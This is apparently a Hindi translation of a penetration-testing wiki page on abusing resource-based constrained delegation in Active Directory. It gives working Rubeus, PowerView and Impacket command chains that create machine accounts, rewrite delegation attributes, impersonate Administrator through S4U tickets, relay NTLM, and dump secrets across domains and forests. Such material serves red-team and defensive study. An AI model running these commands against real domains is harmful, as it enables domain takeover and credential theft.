# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>संसाधन-आधारित प्रतिबंधित प्रत्यायोजन

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>संसाधन-आधारित प्रतिबंधित प्रत्यायोजन की मूल बातें

संसाधन-आधारित प्रतिबंधित प्रत्यायोजन (RBCD), [प्रतिबंधित प्रत्यायोजन](constrained-delegation.md) के समान है, लेकिन विश्वास की दिशा उलटी होती है। पारंपरिक प्रतिबंधित प्रत्यायोजन में दर्ज होता है कि कोई प्रिंसिपल किन सेवाओं को प्रत्यायोजित कर सकता है; RBCD में **लक्ष्य संसाधन** पर दर्ज होता है कि कौन-से प्रिंसिपल उस पर उपयोगकर्ताओं का प्रतिरूपण कर सकते हैं।<sup>[[12]](#references)</sup>

लक्ष्य ऑब्जेक्ट के _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ एट्रिब्यूट में एक सुरक्षा डिस्क्रिप्टर होता है, जो उन प्रिंसिपलों की पहचान करता है जिन्हें उस संसाधन पर अन्य पहचानों की ओर से कार्य करने की अनुमति है।

एक और महत्वपूर्ण अंतर यह है कि मशीन खाते पर पर्याप्त **लेखन अनुमतियाँ** रखने वाला प्रिंसिपल (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` और ऐसे ही अधिकार) _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ सेट कर सकता है। पारंपरिक प्रतिबंधित प्रत्यायोजन को कॉन्फ़िगर करने के लिए आम तौर पर अधिक विशेषाधिकार वाले प्रशासनिक एक्सेस की आवश्यकता होती है।<sup>[[1]](#references)</sup>

अधिक सटीक रूप से, क्लासिक प्रतिबंधित प्रत्यायोजन की सेटिंग बदलने के लिए आम तौर पर डोमेन कंट्रोलर पर `SeEnableDelegationPrivilege` की आवश्यकता होती है; यह अधिकार आमतौर पर अत्यधिक विशेषाधिकार प्राप्त प्रशासकों के पास होता है। RBCD निर्णय को लक्ष्य ऑब्जेक्ट के सुरक्षा डिस्क्रिप्टर पर निर्भर करता है, इसलिए संबंधित कंप्यूटर-ऑब्जेक्ट प्रॉपर्टी पर लेखन एक्सेस उस उपयोगकर्ता अधिकार के बिना भी पर्याप्त हो सकता है।<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>नई अवधारणाएँ

`userAccountControl` में **`TrustedToAuthForDelegation`** फ़्लैग को अक्सर **S4U2Self** की पूर्व-आवश्यकता बताया जाता है, लेकिन यह पूरी बात नहीं है।\
SPN वाला सेवा प्रिंसिपल इस फ़्लैग के बिना भी S4U2Self का अनुरोध कर सकता है। `TrustedToAuthForDelegation` के साथ, लौटाया गया सेवा टिकट **फ़ॉरवर्ड करने योग्य** होता है; इसके बिना, टिकट आम तौर पर **फ़ॉरवर्ड करने योग्य नहीं** होता।<sup>[[5]](#references)</sup>

पारंपरिक प्रतिबंधित प्रत्यायोजन, S4U2Proxy चरण में **फ़ॉरवर्ड करने योग्य न होने वाले TGS** को अस्वीकार कर देता है। RBCD, S4U2Self के इस टिकट को स्वीकार कर सकता है, यदि लक्ष्य का सुरक्षा डिस्क्रिप्टर अनुरोध करने वाली सेवा को अधिकृत करता हो।<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>हमले की संरचना

> यदि आपके पास किसी **कंप्यूटर खाते** पर **लेखन के समकक्ष विशेषाधिकार** हैं, तो आप उस मशीन तक विशेषाधिकार-युक्त पहुँच प्राप्त कर सकते हैं।

मान लें कि हमलावर के पास पहले से ही पीड़ित कंप्यूटर ऑब्जेक्ट पर **लेखन के समकक्ष विशेषाधिकार** हैं।

1. हमलावर **SPN** वाले खाते को **कब्ज़े में लेता है** या **एक खाता बनाता है** ("सेवा A")। डिफ़ॉल्ट रूप से, एक प्रमाणित डोमेन उपयोगकर्ता **_MachineAccountQuota_** द्वारा नियंत्रित, अधिकतम 10 कंप्यूटर ऑब्जेक्ट बना सकता है; कंप्यूटर ऑब्जेक्ट अपने आप उपयोग योग्य SPN प्रदान करता है।
2. हमलावर पीड़ित कंप्यूटर (सेवा B) पर अपने WRITE विशेषाधिकार का **दुरुपयोग** करके **संसाधन-आधारित प्रतिबंधित प्रत्यायोजन को इस तरह कॉन्फ़िगर करता है कि सेवा A उस पीड़ित कंप्यूटर (सेवा B) पर किसी भी उपयोगकर्ता का प्रतिरूपण कर सके**।
3. हमलावर Rubeus का उपयोग करके सेवा A से सेवा B तक, **सेवा B पर विशेषाधिकार-युक्त पहुँच वाले** उपयोगकर्ता के लिए **पूरा S4U हमला** (S4U2Self और S4U2Proxy) करता है।
   1. S4U2Self (कब्ज़े में लिए गए या बनाए गए SPN खाते से): सेवा A को **Administrator का प्रतिनिधित्व करने वाले TGS** (फ़ॉरवर्ड करने योग्य नहीं) का अनुरोध करें।
   2. S4U2Proxy: उस **फ़ॉरवर्ड करने योग्य न होने वाले TGS** का उपयोग करके **पीड़ित होस्ट** को **Administrator** का प्रतिनिधित्व करने वाले सेवा टिकट का अनुरोध करें।
   3. इस RBCD प्रवाह में फ़ॉरवर्ड करने योग्य न होने वाला टिकट फिर भी काम कर सकता है, क्योंकि लक्ष्य संसाधन के सुरक्षा डिस्क्रिप्टर में सेवा A अधिकृत है।
4. हमलावर **pass-the-ticket** कर सकता है और उपयोगकर्ता का **भेष धारण** करके **पीड़ित ServiceB तक पहुँच** प्राप्त कर सकता है।<sup>[[1]](#references)</sup>

`MachineAccountQuota=0` कंप्यूटर बनाने का डिफ़ॉल्ट रास्ता बंद कर देता है, लेकिन लक्षित कंप्यूटर ऑब्जेक्ट पर लिखने के अधिकार या किसी मौजूदा खाते का नियंत्रण नहीं हटाता। SPN-विहीन नियंत्रित सामान्य उपयोगकर्ता को कभी-कभी [SPN-विहीन U2U विधि](#spn-less-cross-domain--cross-forest-rbcd) के ज़रिए प्रतिनिधिकरण करने वाले प्रिंसिपल के रूप में इस्तेमाल किया जा सकता है, जिसमें एक ही डोमेन के भीतर भी यह संभव है। इस रास्ते के लिए अब भी प्रभावी RBCD लिखने का अधिकार, प्रतिनिधिकरण करने वाले उपयोगकर्ता की साख पर नियंत्रण, प्रतिनिधिकरण योग्य प्रतिरूपित पहचान, संगत Kerberos एन्क्रिप्शन व्यवहार और खाते को बाधित करने वाला NT-हैश परिवर्तन आवश्यक हैं। इन्हें अलग-अलग पूर्वापेक्षाओं के रूप में देखें; केवल खाली RBCD एट्रिब्यूट या शून्य कोटा होना न तो सफलता सिद्ध करता है और न ही सुरक्षा।

मौजूदा RBCD डिस्क्रिप्टर में प्रतिनिधिकरण करने वाले कंप्यूटर के बजाय **समूह** का नाम भी हो सकता है। यदि आप SPN वाले कंप्यूटर खाते को नियंत्रित करते हैं और उसे उस समूह में जोड़ सकते हैं, तो नई सदस्यता लक्षित कंप्यूटर के RBCD एट्रिब्यूट को बदले बिना प्रतिनिधिकरण का रास्ता उपलब्ध करा सकती है। यह निष्कर्ष निकालने से पहले कि यह रास्ता काम करता है, समूह की प्रभावी सदस्यता-लेखन ACL (अस्वीकृति ACE सहित), नेस्टेड सदस्यता और टोकन रीफ़्रेश, डिस्क्रिप्टर का ट्रस्टी SID, प्रतिरूपित खाते के प्रतिनिधिकरण प्रतिबंध और लक्षित सेवा SPN जाँचें।

डोमेन के _**MachineAccountQuota**_ की जाँच करने के लिए आप यह उपयोग कर सकते हैं:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>हमला

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>कंप्यूटर ऑब्जेक्ट बनाना

आप **[powermad](https://github.com/Kevin-Robertson/Powermad) का उपयोग करके:**<sup>[[3]](#references)[[4]](#references)</sup> डोमेन में कंप्यूटर ऑब्जेक्ट बना सकते हैं

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>संसाधन-आधारित प्रतिबंधित प्रतिनिधिकरण कॉन्फ़िगर करना

**Active Directory PowerShell मॉड्यूल का उपयोग करना**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**powerview का उपयोग करना**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>पूरा S4U हमला करना (Windows/Rubeus)

सबसे पहले, हमने पासवर्ड `123456` के साथ नया Computer ऑब्जेक्ट बनाया, इसलिए हमें उस पासवर्ड का हैश चाहिए:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

इससे उस खाते के RC4 और AES हैश प्रिंट होंगे।\
अब हमला किया जा सकता है:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Rubeus के `/altservice` पैरामीटर का उपयोग करके, केवल एक बार अनुरोध करके, आप अधिक सेवाओं के लिए अतिरिक्त टिकट बना सकते हैं:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> उपयोगकर्ताओं को **"खाता संवेदनशील है और उसे प्रतिनिधिकृत नहीं किया जा सकता।"** के रूप में चिह्नित किया जा सकता है। यदि यह फ़्लैग सक्षम है, तो इस प्रतिनिधिकरण प्रवाह के माध्यम से खाते का प्रतिरूपण नहीं किया जा सकता। विश्लेषण के दौरान BloodHound यह गुण दिखाता है।

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Linux टूलिंग: Impacket के साथ शुरू से अंत तक RBCD (2024 और उसके बाद)

यदि आप Linux से काम कर रहे हैं, तो आधिकारिक Impacket टूल का उपयोग करके पूरी RBCD श्रृंखला पूरी कर सकते हैं:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

टिप्पणियाँ
- यदि LDAP signing/LDAPS लागू है, तो `impacket-rbcd -use-ldaps ...` का उपयोग करें।
- AES कुंजियों को प्राथमिकता दें; कई आधुनिक डोमेन RC4 को प्रतिबंधित करते हैं। Impacket और Rubeus, दोनों केवल AES वाले फ़्लो का समर्थन करते हैं।
- Impacket कुछ टूल के लिए `sname` को (“AnySPN”) फिर से लिख सकता है, लेकिन जब भी संभव हो सही SPN प्राप्त करें (जैसे, CIFS/LDAP/HTTP/HOST/MSSQLSvc)।

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>SPN-विहीन, केवल-Kerberos डेलिगेटर के लिए रिफ़्लेक्टिव RBCD

**`msDS-AllowedToDelegateTo` वाला, लेकिन SPN या `TrustedToAuthForDelegation` के बिना, एक समझौता किया गया उपयोगकर्ता** सामान्य S4U2Self के साथ आवश्यक फ़ॉरवर्डेबल एविडेंस टिकट उत्पन्न नहीं कर सकता सामान्य S4U2Self के साथ [केवल Kerberos constrained delegation](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation)।<sup>[[1]](#references)[[18]](#references)</sup> यदि वह उपयोगकर्ता अपने **स्वयं के** AD ऑब्जेक्ट पर RBCD लिख सकता है, हमलावर के नियंत्रण वाला, SPN-युक्त खाता पहले *उपयोगकर्ता को* डेलिगेट कर सकता है।<sup>[[1]](#references)[[18]](#references)</sup> इस RBCD चरण से प्रतिरूपित उपयोगकर्ता के लिए SPN-विहीन खाते का फ़ॉरवर्डेबल टिकट मिलता है, जो समझौता किए गए खाते की क्लासिक डेलिगेशन अनुमति-सूची में मौजूद SPN के लिए दूसरे S4U2Proxy का एविडेंस बन जाता है।<sup>[[18]](#references)[[19]](#references)</sup>

SPN-विहीन पहले चरण के लिए, सहायक खाते के S4U2Proxy अनुरोध में **U2U** का उपयोग होना चाहिए: `enc-tkt-in-skey` से KDC, SPN कुंजी खोजने के बजाय डेलिगेटर की TGT सेशन कुंजी से टिकट एन्क्रिप्ट करता है।<sup>[[18]](#references)[[19]](#references)</sup> KDC को `PA-PAC-OPTIONS` में RBCD बिट की भी ज़रूरत होती है, डेलिगेटर की TGT और S4U2Self एविडेंस टिकट की।<sup>[[18]](#references)[[20]](#references)</sup> लेखक के Impacket `getST.py` फ़ोर्क में इस अनुरोध के लिए `-nospn` और `-tgt` जोड़े गए हैं; `-nospn`/`-tgt` का समर्थन अपस्ट्रीम Impacket PR #2324 में शामिल है, इसलिए लिंक किए गए फ़ोर्क का उपयोग करें; यह न मानें कि मानक `getST.py` यह चरण समर्थित करता है।<sup>[[18]](#references)[[20]](#references)</sup>

इस उदाहरण में माना गया है कि `svc_web` से समझौता किया गया है, वह अपना RBCD एट्रिब्यूट लिख सकता है और उसे `host/dc01.corp.local` पर डेलिगेट करने की अनुमति है। यह भी माना गया है कि SPN-युक्त सहायक खाता बनाया जा सकता है, RC4 की अनुमति है और चुने गए `Administrator` को डेलिगेट किया जा सकता है। समझौता किए गए खाते के NT हैश से **RC4 TGT** का अनुरोध करें। लेखक के फ़ोर्क से **पहला** `getST.py` चलाएँ; `describeTicket.py` का आउटपुट जाँचें और नीचे उसकी **RC4 TGT सेशन कुंजी** डालें। आख़िरी `getST.py` मानक Impacket का हो सकता है। NT हैश बदलने से **पहले** TGT अनुरोध करें; इस बदलाव से सेवा खाता तब तक बाधित रहेगा, जब तक उसका पासवर्ड रीसेट न हो जाए।<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

नीचे दिए गए [SPN-विहीन RBCD मार्ग](#spn-less-cross-domain--cross-forest-rbcd) के विपरीत, इस चेन में SPN-विहीन खाते का उपयोग **पहले RBCD लक्ष्य और फिर क्लासिक KCD डेलिगेटर** के रूप में होता है। इसके लिए अब भी SPN वाले एक अन्य नियंत्रित खाते की ज़रूरत है। यदि `MachineAccountQuota=0` है, तो पहले से नियंत्रित SPN खाते को नए कंप्यूटर की जगह इस्तेमाल किया जा सकता है; केवल शून्य कोटा होने से यह रास्ता नहीं रुकता।<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>डोमेन-पार और फ़ॉरेस्ट-पार RBCD

यदि आपके नियंत्रण वाला **डेलिगेटिंग प्रिंसिपल** **रिसोर्स कंप्यूटर** से **अलग डोमेन** (या यहाँ तक कि **अलग फ़ॉरेस्ट**) में रहता है, तो दुरुपयोग फिर भी **RBCD** ही है, लेकिन टिकट का प्रवाह अब सामान्य एकल-डोमेन `S4U2Self -> S4U2Proxy` वाला नहीं रहता।

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>डोमेन-पार RBCD: विदेशी प्रिंसिपल को SID से कॉन्फ़िगर करें

जब आप **अलग डोमेन** से `msDS-AllowedToActOnBehalfOfOtherIdentity` सेट करते हैं, तो विदेशी मशीन/उपयोगकर्ता को लक्ष्य डोमेन LDAP में **नाम से ढूँढ़ना संभव नहीं हो सकता**। ऐसी स्थिति में, डेलिगेशन एंट्री को उसके sAMAccountName/UPN के बजाय विदेशी प्रिंसिपल के **SID** से कॉन्फ़िगर करें।

यह तब विशेष रूप से प्रासंगिक है, जब आप `ntlmrelayx.py` से LDAP पर NTLM रिले कर रहे हों:<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` `ntlmrelayx.py` को `--escalate-user` को SID के रूप में मानने को कहता है, जो तब आवश्यक होता है जब प्रतिनिधि खाता लक्ष्य डोमेन का न हो।
- भले ही टूल `User not found in LDAP` दिखाए, फिर भी प्रतिनिधि सेटिंग लिखना सफल हो सकता है, क्योंकि सुरक्षा डिस्क्रिप्टर बाहरी SID को सीधे संग्रहीत करता है।

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>क्रॉस-डोमेन RBCD: क्रॉस-रीयलम S4U क्रम

बाहरी प्रिंसिपल के `msDS-AllowedToActOnBehalfOfOtherIdentity` में शामिल हो जाने के बाद, काम करने वाला क्रॉस-डोमेन प्रवाह यह है:<sup>[[9]](#references)[[13]](#references)</sup>

1. प्रतिनिधि प्रिंसिपल के अपने डोमेन से उसका **TGT** प्राप्त करें।
2. `krbtgt/<target-domain>` के लिए **रेफ़रल TGT** का अनुरोध करें।
3. लक्ष्य-डोमेन DC पर प्रतिरूपित उपयोगकर्ता के लिए **क्रॉस-रीयलम S4U2Self रेफ़रल** का अनुरोध करें।
4. प्रतिनिधि डोमेन में उस उपयोगकर्ता के लिए वास्तविक **S4U2Self** टिकट का अनुरोध करें।
5. लक्ष्य डोमेन के लिए रेफ़रल टिकट पाने हेतु प्रतिनिधि डोमेन में **S4U2Proxy** करें।
6. `cifs/host.target`, `host/host.target` आदि के लिए सेवा टिकट पाने हेतु लक्ष्य-डोमेन DC पर अंतिम **S4U2Proxy** करें।

इसीलिए Linux के सामान्य टूल अक्सर क्रॉस-डोमेन RBCD में विफल होते हैं:<sup>[[9]](#references)</sup>
- अनुरोध का **realm** , `TGS-REQ` में उपयोग किए गए TGT के realm से अलग हो सकता है।
- इस क्रम में **अलग-अलग S4U2Proxy चरण** आवश्यक हैं; केवल `S4U2Self` या `S4U2Self` के तुरंत बाद एक ही `S4U2Proxy` करना पर्याप्त नहीं है।

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>Linux से क्रॉस-डोमेन RBCD

Synacktiv ने Impacket का `getST.py` कार्यान्वयन प्रकाशित किया, जो दोनों KDC को स्पष्ट रूप से संभालकर Linux से क्रॉस-रीयलम क्रम को दोहराता है:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

व्यावहारिक तौर पर, नए आर्ग्युमेंट ये हैं:
- `-dc-ip`: **प्रतिनिधि** डोमेन का DC
- `-targetdomain`: **रिसोर्स कंप्यूटर** का डोमेन
- `-targetdc`: **रिसोर्स** डोमेन का DC

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>क्रॉस-फ़ॉरेस्ट RBCD की सीमाएँ

क्रॉस-फ़ॉरेस्ट RBCD की एक महत्वपूर्ण सीमा है: **प्रतिरूपित उपयोगकर्ता उसी फ़ॉरेस्ट का होना चाहिए जिसमें प्रतिनिधि प्रिंसिपल है**। दूसरे शब्दों में, यदि आपका नियंत्रित मशीन खाता `valhalla.local` में है और लक्ष्य रिसोर्स `asgard.local` में है, तो आप आम तौर पर RBCD के ज़रिए उस रिसोर्स पर मनमाने `asgard.local` उपयोगकर्ताओं का प्रतिरूपण **नहीं** कर सकते।<sup>[[9]](#references)</sup>

फिर भी इसका दुरुपयोग संभव है, जब:
- दूसरे फ़ॉरेस्ट में रिसोर्स होस्ट पर **प्रतिनिधि फ़ॉरेस्ट** का उपयोगकर्ता **स्थानीय एडमिन** हो (या किसी अन्य तरीके से विशेषाधिकार प्राप्त हो)।
- एक ट्रस्ट आवश्यक प्रमाणीकरण पथ की अनुमति देता है और विदेशी SID को लक्ष्य कंप्यूटर के सुरक्षा डिस्क्रिप्टर में स्वीकार किया जाता है

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>क्रॉस-फ़ॉरेस्ट RBCD प्रोटोकॉल की विशेषताएँ

क्रॉस-फ़ॉरेस्ट RBCD केवल “क्रॉस-डोमेन और एक ट्रस्ट” नहीं है। देखे गए फ़्लो में दो ऐसी विशेषताएँ शामिल हैं जिन्हें आम टूलिंग ऐतिहासिक रूप से नज़रअंदाज़ करती रही है:<sup>[[9]](#references)</sup>

1. एक अतिरिक्त **S4U2Proxy** अनुरोध, जो **`PA-PAC-OPTIONS=branch-aware`** सेट करता है
2. अंतिम सर्विस टिकट, जो अन्य etype का अनुरोध किए जाने पर भी **RC4** का उपयोग करके लौटाया जा सकता है

व्यावहारिक फ़्लो यह है:

1. फ़ॉरेस्ट A में डेलिगेट करने वाले प्रिंसिपल के लिए TGT प्राप्त करें।
2. फ़ॉरेस्ट A में प्रतिरूपित उपयोगकर्ता के लिए **S4U2Self** का अनुरोध करें।
3. फ़ॉरेस्ट B के लिए रेफ़रल TGT प्राप्त करने हेतु फ़ॉरेस्ट A में **S4U2Proxy** का अनुरोध करें।
4. फ़ॉरेस्ट B के लिए एक और रेफ़रल TGT प्राप्त करने के लिए, फ़ॉरेस्ट A में दूसरा **S4U2Proxy** भेजें—अतिरिक्त टिकट के रूप में S4U2Self टिकट **के बिना** , लेकिन `branch-aware` सक्षम करके।
5. वैकल्पिक रूप से, डेलिगेट करने वाले प्रिंसिपल के लिए फ़ॉरेस्ट B में सामान्य सर्विस टिकट का अनुरोध करें (अंतिम दुरुपयोग के लिए इस टिकट की आवश्यकता नहीं है)।
6. चरण 3 और 4 के रेफ़रल टिकटों का उपयोग करके, लक्ष्य SPN के लिए प्रतिरूपित फ़ॉरेस्ट-A उपयोगकर्ता का अंतिम **S4U2Proxy** टिकट फ़ॉरेस्ट B में अनुरोध करें।

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>Linux से क्रॉस-फ़ॉरेस्ट RBCD

Synacktiv Impacket की उसी ब्रांच में इस लॉजिक के लिए `-forest` स्विच जोड़ा गया है:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>रिकर्सिव मल्टी-डोमेन RBCD (3+ डोमेन)

**मल्टी-डोमेन फ़ॉरेस्ट** में, **S4U2Self** और **S4U2Proxy** दोनों एक रेफ़रल के बाद रुकने के बजाय **रिकर्सिव** हो सकते हैं:

- **रिकर्सिव S4U2Self**: पहला `S4U2Self` **प्रतिरूपित उपयोगकर्ता के डोमेन** को भेजा जाता है; बीच के पैरेंट/चाइल्ड हॉप सामान्य `TGS-REQ` रेफ़रल के ज़रिए पार किए जाते हैं `krbtgt/<REALM>`, और **अंतिम `S4U2Self`** **डेलिगेट करने वाले प्रिंसिपल के अपने डोमेन** में भेजा जाता है।
- इसका अर्थ है कि किसी मशीन अकाउंट के लिए **केवल TGT होना** ही उसी फ़ॉरेस्ट के किसी दूसरे डोमेन के **एडमिन का प्रतिरूपण** करने और `cifs/host`, `host/host`, `wsman/host` आदि का अनुरोध करने के लिए पर्याप्त हो सकता है।
- **रिकर्सिव S4U2Proxy** भी इसी तरह ट्रस्ट चेन का अनुसरण करता है: बीच के हॉप अगले `krbtgt/<REALM>` रेफ़रल का अनुरोध करते समय पिछले टिकट को TGT के रूप में फिर इस्तेमाल करते हैं, और केवल अंतिम हॉप अंतिम सर्विस टिकट लौटाता है।<sup>[[10]](#references)</sup>

समान फ़ॉरेस्ट का एक व्यावहारिक उदाहरण है:

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>SPN-रहित क्रॉस-डोमेन / क्रॉस-फ़ॉरेस्ट RBCD

यदि **डेलिगेट करने वाला प्रिंसिपल ऐसा उपयोगकर्ता है जिसके पास SPN नहीं है**, तो अंतिम रिकर्सिव `S4U2Self` **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** त्रुटि के साथ विफल हो जाता है। इसका उपाय है कि **केवल अंतिम हॉप को `S4U2Self+U2U` के रूप में फिर से आज़माएँ**।<sup>[[10]](#references)</sup>

दुरुपयोग की शृंखला का संक्षिप्त रूप:

1. **NT हैश** से प्रमाणित करें, ताकि KDC को **RC4-HMAC (etype 23)** चुनने की ओर धकेला जा सके।
2. पहले **`-self -u2u`** का अनुरोध करें और उस टिकट को बाद के प्रॉक्सी चरण से अलग रखें।
3. `describeTicket.py` से **TGT सत्र कुंजी** निकालें।
4. `changepasswd.py -newhashes <session_key>` का उपयोग करके उपयोगकर्ता के **NT हैश** को उस **सत्र कुंजी** से बदलें।
5. अलग **`-proxy`** अनुरोध के दौरान `S4U2Self+U2U` टिकट को **`-additional-ticket`** के रूप में दोबारा इस्तेमाल करें।

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

संचालन संबंधी सावधानियाँ:

- जब **पहला विश्वसनीय हॉप पहले से ही कोई दूसरा फ़ॉरेस्ट हो**, तो मूल Windows व्यवहार से मेल खाने के लिए **ब्रांच-अवेयर** एल्गोरिदम (`getST.py ... -forest`) को प्राथमिकता दें। यदि विदेशी फ़ॉरेस्ट शृंखला में केवल **बाद में** पहुँचता है, तो बिना ब्रांच-अवेयर वाला रिकर्सिव प्रवाह अब भी काम कर सकता है।<sup>[[9]](#references)</sup>
- हाल के **Windows Server 2022/2025** DCs पर, RC4 को बाध्य करने का प्रयास **`KDC_ERR_ETYPE_NOSUPP`** के साथ विफल हो सकता है, क्योंकि RC4 को चरणबद्ध तरीके से हटाया जा रहा है; इससे **SPN-रहित RBCD असंभव** हो सकता है, जबकि क्लासिक SPN-आधारित RBCD अब भी AES के साथ काम करता है।<sup>[[15]](#references)</sup>
